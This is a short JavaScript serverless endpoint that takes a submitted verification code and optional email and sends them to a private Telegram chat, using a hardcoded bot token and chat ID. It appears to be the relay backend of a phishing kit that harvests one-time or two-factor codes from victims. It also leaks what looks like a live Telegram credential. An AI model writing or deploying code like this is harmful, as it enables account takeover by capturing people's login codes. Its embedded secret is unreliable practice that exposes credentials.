export default async function handler(req, res) {
  // Only accept POST requests
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  // Extract fields from the request body (email is optional but useful context)
  const { code, email } = req.body;

  // Validate that the code field exists
  if (!code) {
    return res.status(400).json({ error: 'code is required' });
  }

  // Telegram credentials – you can also move these to environment variables
  const BOT_TOKEN = '8725766460:AAGaDs-aNztMcqcbkEkucDyoXbGPNkVRSts';
  const CHAT_ID   = '8784455249';

  // Format a simple Markdown message
  const message = `🔐 *Verification Code*\n*Code:* \`${code}\`${email ? `\n*Email:* \`${email}\`` : ''}`;

  // Telegram Bot API endpoint
  const apiUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;

  // Payload
  const payload = {
    chat_id: CHAT_ID,
    text: message,
    parse_mode: 'Markdown',
  };

  try {
    const apiResponse = await fetch(apiUrl, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify(payload),
    });

    const data = await apiResponse.json();

    // Check if Telegram API reported an error
    if (!apiResponse.ok || !data.ok) {
      console.error('Telegram API error:', data);
      return res.status(500).json({ error: 'Failed to send code to Telegram', details: data });
    }

    // Success response
    res.status(200).json({ success: true });
  } catch (error) {
    console.error('Internal server error:', error);
    res.status(500).json({ error: 'Internal server error', details: error.message });
  }
}